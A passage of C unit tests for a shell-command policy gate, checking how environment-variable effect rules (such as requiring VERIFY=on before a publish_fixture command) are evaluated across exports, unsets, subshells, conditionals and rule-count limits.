  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(private_worker);

  sg_effect_rule_t interleaved[] = {rule, rule, rule, rule};
  interleaved[1].id = 617;
  interleaved[1].first.kind = SG_EFFECT_COMMAND_ENV_LITERAL;
  interleaved[1].first.environment_assignment = "MODE=stable";
  interleaved[1].first.environment_assignment_length =
      sizeof("MODE=stable") - 1u;
  interleaved[2].id = 618;
  interleaved[2].first.environment_name = "OTHER";
  interleaved[3].id = 619;
  interleaved[3].action = SG_EFFECT_REQUIRE;
  interleaved[3].outcome = SG_VERDICT_REVIEW;
  CHECK(sg_gate_set_effect_rules(gate, interleaved, 4) == SG_OK);
  check_with_limits(gate, "unset -v TRACK && export OTHER=yes && build",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 618);
  check_with_limits(gate,
                    "unset -v TRACK && unset -v OTHER && MODE=stable build",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "unset -v OTHER && build", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_REVIEW, 619);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t rotation[] = {rule, rule, rule, rule};
  rotation[1].first.environment_name = "OTHER";
  rotation[2].first.environment_name = "THIRD";
  rotation[3].first.environment_name = "FINAL";
  for (unsigned j = 0; j < 4; ++j)
    rotation[j].id = 622 + j;
  CHECK(sg_gate_set_effect_rules(gate, rotation, 4) == SG_OK);
  check_with_limits(
      gate,
      "unset -v TRACK && unset -v OTHER && unset -v THIRD && FINAL=x build",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 625);
  check_with_limits(gate, "unset -v TRACK && OTHER=x build", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 623);
  check_with_limits(gate, "THIRD=x build", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 624);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  enum { RULES = 5000 };
  sg_effect_rule_t *many = malloc(RULES * sizeof(*many));
  CHECK(many);
  for (unsigned j = 0; j < RULES; ++j) {
    many[j] = rule;
    many[j].id = 10000u + j;
    many[j].first.environment_name = j % 2 ? "TRACK" : "OTHER";
  }
  many[RULES - 1u].first.environment_name = "THIRD";
  CHECK(sg_gate_set_effect_rules(gate, many, RULES) == SG_OK);
  free(many);
  check_with_limits(
      gate, "unset -v TRACK && unset -v OTHER && export THIRD=yes && build",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 14999);
  check_with_limits(gate, "unset -v TRACK && unset -v OTHER && build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  /* Physical cache hits do not grant more effect-plan work budget.
   * Alternating names still owe the same logical DFA walk charge. */
  char long_source[512] = "unset -v TRACK && unset -v OTHER && { ";
  for (unsigned j = 0; j < 48u; ++j)
    strcat(long_source, "build; ");
  strcat(long_source, "}");
  CHECK(shell_dep_graph_parse(long_source, strlen(long_source), "/project",
                              &limits, &graph) == SHELL_DEP_OK);
  sg_effect_rule_t *capacity = malloc(SG_EFFECT_MAX_RULES * sizeof(*capacity));
  CHECK(capacity);
  for (unsigned j = 0; j < SG_EFFECT_MAX_RULES; ++j) {
    capacity[j] = rule;
    capacity[j].id = 20000u + j;
  }
  CHECK(sg_gate_set_effect_rules(gate, capacity, SG_EFFECT_MAX_RULES) == SG_OK);
  sg_effect_result_t charged;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &charged) ==
        SG_OK);
  CHECK(charged.status == SG_EFFECT_NO_MATCH);
  for (unsigned j = 1; j < SG_EFFECT_MAX_RULES; j += 2)
    capacity[j].first.environment_name = "OTHER";
  CHECK(sg_gate_set_effect_rules(gate, capacity, SG_EFFECT_MAX_RULES) == SG_OK);
  free(capacity);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &charged) ==
        SG_ERR_TRUNC);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t invalid = rule;
  invalid.first.environment_name = "TRACK=value";
  invalid.first.environment_name_length = sizeof("TRACK=value") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second = invalid.first;
  invalid.join = SG_EFFECT_JOIN_OWNER;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.action = SG_EFFECT_RESTRICT_ON_MATCH;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, "TRACK=local build", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 613);

  sg_gate_free(gate);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_effective_launch_environment(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  st_policy_t *commands = command_policy("publish_fixture");
  add_command_pattern(commands, "publish_fixture --explicit");
  add_command_pattern(commands, "publish_fixture --verify=on");
  add_command_pattern(commands, "publish_fixture --verify=off");
  add_command_pattern(commands, "command -- publish_fixture");
  add_command_pattern(commands, "export *");
  add_command_pattern(commands, "export * *");
  add_command_pattern(commands, "command -- export *");
  add_command_pattern(commands, "builtin unset -v *");
  add_command_pattern(commands, "unset -v *");
  add_command_pattern(commands, "export * * *");
  add_command_pattern(commands, "export -n * *");
  add_command_pattern(commands, "command -- export * *");
  add_command_pattern(commands, "builtin unset -v * *");
  add_command_pattern(commands, "unset -v * *");
  add_command_pattern(commands, "cd /project/other");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "false");
  st_policy_t *owner = command_policy("publish_fixture");
  add_command_pattern(owner, "command -- publish_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 60100,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_ENV_EFFECTIVE_LITERAL,
                .environment_assignment = "VERIFY=on",
                .environment_assignment_length = sizeof("VERIFY=on") - 1u,
                .owner_policy = owner},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  check_with_limits(gate, "export VERIFY=on && publish_fixture", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export VERIFY=off && publish_fixture", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 60100);
  check_with_limits(gate,
                    "export VERIFY=on && cd /project/other && publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "export VERIFY=off && cd /project/other && publish_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "export VERIFY=on && { cd /project/other || "
                    "publish_fixture; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "export VERIFY=on; cd /project/other && publish_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "export VERIFY=on && cd /project/other && "
                    "VERIFY=\"$input\" publish_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "export VERIFY=on && (cd /project/other "
                    "&& publish_fixture) && publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "export VERIFY=off && (cd /project/other)"
                    " && publish_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "publish_fixture", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 60100);
  CHECK(shell_dep_graph_validate(&graph).valid);
  check_with_limits(gate,
                    "if probe; then export VERIFY=o'n'; else export "
                    "VERIFY=\"on\"; fi && publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if probe; then export VERIFY=on; else export VERIFY=off; "
                    "fi && publish_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "unset -v VERIFY && publish_fixture", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "export VERIFY=on && export -n VERIFY && publish_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "export VERIFY=off && VERIFY=on publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export VERIFY=on && VERIFY=off publish_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "export VERIFY=on && VERIFY=\"$input\" publish_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "export VERIFY=on && VERIFY+=x publish_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "export VERIFY=on; publish_fixture", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "! export VERIFY=on || publish_fixture", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export VERIFY=on || publish_fixture", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "export VERIFY=on <fixture && publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export VERIFY=on <fixture || publish_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "(export VERIFY=on); publish_fixture", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "false && export VERIFY=on; publish_fixture", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "export VERIFY=on && [[ a == a ]] | publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export VERIFY=off && [[ a == a ]] | publish_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "command -- export VERIFY=on && command -- publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "builtin unset -v VERIFY && command -- publish_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "export VERIFY=on OTHER=yes && publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export VERIFY=on && { probe; publish_fixture; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "export VERIFY=off OTHER=yes VERIFY=o'n' && publish_fixture",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "export VERIFY=on OTHER=yes VERIFY=off && publish_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "if probe; then export OTHER=yes VERIFY=o'n'; else "
                    "export VERIFY=\"on\" OTHER=other; fi && publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if probe; then export VERIFY=on OTHER=one; else "
                    "export OTHER=two VERIFY=off; fi && publish_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate,
      "export OTHER=yes VERIFY=on && unset -v OTHER VERIFY && publish_fixture",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate,
      "export VERIFY=on OTHER=yes && export -n OTHER VERIFY && publish_fixture",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate,
      "command -- export OTHER=yes VERIFY=on && command -- publish_fixture",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "export VERIFY=on OTHER=yes && builtin unset -v OTHER "
                    "VERIFY && command -- publish_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "export VERIFY=on OTHER=yes && VERIFY=off publish_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate, "export VERIFY=on OTHER=yes && VERIFY=$input publish_fixture",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "(export VERIFY=on && publish_fixture)", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "(export VERIFY=off && publish_fixture)", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "(export VERIFY=on) && publish_fixture", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate, "export VERIFY=on && (export VERIFY=off) && publish_fixture",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "export VERIFY=off && (export VERIFY=on) && publish_fixture",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "export VERIFY=on && { (export VERIFY=off && false) || "
                    "publish_fixture; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "export VERIFY=on && (export VERIFY=off && exit 0) && "
                    "publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "(export VERIFY=on && (export VERIFY=off) && publish_fixture)",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( { export VERIFY=on; } && publish_fixture )",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( ! export VERIFY=on || publish_fixture )", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "(export VERIFY=on; publish_fixture)", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "(export VERIFY=on || publish_fixture)", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate, "export VERIFY=on && ( export OTHER=value && publish_fixture )",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "unset -v VERIFY && ( export VERIFY=on ) && publish_fixture",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate,
      "( if probe; then export VERIFY=o\"n\"; else export VERIFY=\"on\"; fi "
      "&& publish_fixture )",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate,
      "( if probe; then export VERIFY=on; else export VERIFY=off; fi && "
      "publish_fixture )",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "( export VERIFY=on && command -- publish_fixture )",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( export VERIFY=on && VERIFY=off publish_fixture )",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "( export VERIFY=on && VERIFY=$input publish_fixture )",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "( export VERIFY=$input && publish_fixture )",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "( export VERIFY=on && publish_fixture ) &", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "( export \"VERIFY=on\" && publish_fixture )",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate, "( export VERIFY='' && publish_fixture )", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate, "(command -- export VERIFY=on && command -- publish_fixture)",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "(builtin export VERIFY=on && publish_fixture)",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "export VERIFY=on && ( export -n VERIFY && publish_fixture )",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate, "export VERIFY=on && ( unset -v VERIFY && publish_fixture )",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate, "export VERIFY=on && ( unset -v VERIFY ) && publish_fixture",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "export VERIFY=on && ( export -n VERIFY ) && publish_fixture",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate,
      "export VERIFY=on && ( builtin unset -v VERIFY && publish_fixture )",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate, "export VERIFY=on && ( export -n VERIFY || publish_fixture )",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "( builtin export VERIFY=on <fixture && publish_fixture )",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "( builtin export VERIFY=on <fixture || publish_fixture )",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate, "( builtin export VERIFY=on >\"$fixture\" && publish_fixture )",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate, "( export VERIFY=off OTHER=yes VERIFY=on && publish_fixture )",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "( export VERIFY=on OTHER=yes VERIFY=off && publish_fixture )",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "export VERIFY=on && ( builtin unset -v OTHER VERIFY && "
                    "publish_fixture )",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate, "export VERIFY=on && ( export -n OTHER VERIFY && publish_fixture )",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate, "export VERIFY=on && ( unset -v OTHER ANOTHER && publish_fixture )",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "( export VERIFY=on OTHER=$input && publish_fixture )",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(
      gate, "export VERIFY=on && ( unset -v \"$input\" && publish_fixture )",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "export VERIFY=on && ( ( export -n VERIFY && exit 0 ) && "
                    "publish_fixture )",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "( ulimit -S -n 64 && export VERIFY=on && publish_fixture )",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "( export VERIFY=on && umask 077 && publish_fixture )",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( export VERIFY=on | publish_fixture )", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60100);
  check_with_limits(gate,
                    "( export VERIFY=on && [[ a == a ]] | publish_fixture )",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  shell_dep_limits_t no_env_capture = limits;
  no_env_capture.capture_launch_env = false;
  static const char uncaptured[] =
      "export OTHER=yes VERIFY=on && publish_fixture";
  CHECK(shell_dep_graph_parse(uncaptured, sizeof(uncaptured) - 1u, "/project",
                              &no_env_capture, &graph) == SHELL_DEP_OK);
  sg_effect_result_t uncaptured_effect;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK,
                                 &uncaptured_effect) == SG_OK);
  CHECK(uncaptured_effect.status == SG_EFFECT_UNKNOWN &&
        uncaptured_effect.verdict == SG_VERDICT_DENY &&
        uncaptured_effect.rule_id == 60100);
  check_with_limits(gate,
                    "export OTHER=yes VERIFY=on && VERIFY=on publish_fixture",
                    &no_env_capture, SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_rule_t empty = rule;
  empty.first.environment_assignment = "VERIFY=";
  empty.first.environment_assignment_length = sizeof("VERIFY=") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &empty, 1) == SG_OK);
  check_with_limits(gate, "export VERIFY='' && publish_fixture", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "unset -v VERIFY && publish_fixture", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t deny_if = rule;
  deny_if.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &deny_if, 1) == SG_OK);
  check_with_limits(gate, "publish_fixture", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export VERIFY=off && publish_fixture", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t pair[] = {rule, rule};
  pair[1].id = 60101;
  pair[1].first.environment_assignment = "VERIFY=off";
  pair[1].first.environment_assignment_length = sizeof("VERIFY=off") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, pair, 2) == SG_OK);
  check_with_limits(gate, "export VERIFY=on && publish_fixture", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60101);
  check_with_limits(gate, "export VERIFY=off && publish_fixture", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t presence[] = {rule, rule};
  presence[1].id = 60102;
  presence[1].outcome = SG_VERDICT_DENY_ESCALATE;
  presence[1].first.kind = SG_EFFECT_COMMAND_ENV_ABSENT;
  presence[1].first.environment_name = "OTHER";
  presence[1].first.environment_name_length = sizeof("OTHER") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, presence, 2) == SG_OK);
  check_with_limits(gate,
                    "export VERIFY=on && unset -v OTHER && publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "export VERIFY=on && export OTHER=yes && publish_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY_ESCALATE, 60102);
  presence[1].first.environment_name = "VERIFY";
  presence[1].first.environment_name_length = sizeof("VERIFY") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, presence, 2) == SG_OK);
  check_with_limits(gate,
                    "if probe; then export VERIFY=on; else export VERIFY=off; "
                    "fi && publish_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY_ESCALATE, 60102);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_t *explicit_shape = command_policy("publish_fixture --verify=on");
  add_command_pattern(explicit_shape, "publish_fixture --verify=off");
  sg_effect_operand_model_t declared_setting = {
      .shape_policy = explicit_shape,
      .command = {.data = "publish_fixture",
                  .length = sizeof("publish_fixture") - 1u},
      .argument = 1u,
      .operand_prefix = {.data = "--verify=",
                         .length = sizeof("--verify=") - 1u},
  };
  sg_effect_rule_t settings[] = {
      rule,
      {.id = 60103,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_LAST_SETTING_IS,
                 .setting_value = "on",
                 .setting_value_length = sizeof("on") - 1u,
                 .owner_policy = explicit_shape,
                 .operand_model = &declared_setting}},
  };
  CHECK(sg_gate_set_effect_rules(gate, settings, 2) == SG_OK);
  check_with_limits(gate, "export VERIFY=off && publish_fixture --verify=on",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export VERIFY=on && publish_fixture --verify=off",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60103);
  check_with_limits(gate, "export VERIFY=on && publish_fixture", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export VERIFY=off && publish_fixture", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60100);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(explicit_shape);
  sg_gate_free(gate);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_effective_environment_precedence_set(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("transport_fixture");
  add_command_pattern(commands, "export * *");
  st_policy_t *owner = command_policy("transport_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  char spec[] = "PRIMARY:FALLBACK=6:strict,6:modern,";
  sg_effect_rule_t rule = {
      .id = 60112,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_ENV_EFFECTIVE_PRECEDENCE_IN_SET,
                .owner_policy = owner,
                .environment_precedence = spec,
                .environment_precedence_length = sizeof(spec) - 1u},
  };
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  spec[19] = 'X'; /* Installing preserves the original value bytes. */
  check_with_limits(gate, "PRIMARY=strict transport_fixture", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "export PRIMARY='' FALLBACK=modern && transport_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "PRIMARY=legacy FALLBACK=modern transport_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60112);
  check_with_limits(gate, "PRIMARY=$unknown FALLBACK=modern transport_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60112);
  static const char local[] = "PRIMARY=modern transport_fixture";
  static const char inherit[] =
      "export PRIMARY='' FALLBACK=modern && transport_fixture";
  sg_effect_result_t borrowed;
  CHECK(shell_dep_graph_parse(local, sizeof local - 1u, "/project", &limits,
                              &graph) == SHELL_DEP_OK);
  sg_test_alloc_fail_at(1);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &borrowed) ==
        SG_OK);
  CHECK(borrowed.status == SG_EFFECT_NO_MATCH && sg_test_alloc_count() == 0);
  sg_test_alloc_reset();
  CHECK(shell_dep_graph_parse(inherit, sizeof inherit - 1u, "/project", &limits,
                              &graph) == SHELL_DEP_OK);
  sg_test_alloc_fail_at(1);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &borrowed) ==
        SG_ERR_MEMORY);
  sg_test_alloc_reset();
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &borrowed) ==
        SG_OK);
  CHECK(borrowed.status == SG_EFFECT_NO_MATCH && sg_test_alloc_count() == 1);
  sg_test_alloc_reset();
  spec[19] = 's';
  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "PRIMARY=$unknown FALLBACK=legacy transport_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "PRIMARY=legacy transport_fixture", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60112);
  static const char malformed[] = "PRIMARY:FALLBACK=6:strict,9:modern,";
  rule.first.environment_precedence = malformed;
  rule.first.environment_precedence_length = sizeof(malformed) - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_effective_environment_precedence(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  st_policy_t *commands = command_policy("publish_fixture");
  add_command_pattern(commands, "publish_fixture --verify=on");
  add_command_pattern(commands, "publish_fixture --verify=off");
  add_command_pattern(commands, "export *");
  add_command_pattern(commands, "export * *");
  add_command_pattern(commands, "export * * * *");
  add_command_pattern(commands, "unset -v *");
  add_command_pattern(commands, "unset -v * *");
  add_command_pattern(commands, "unset -v * * *");
  add_command_pattern(commands, "false");
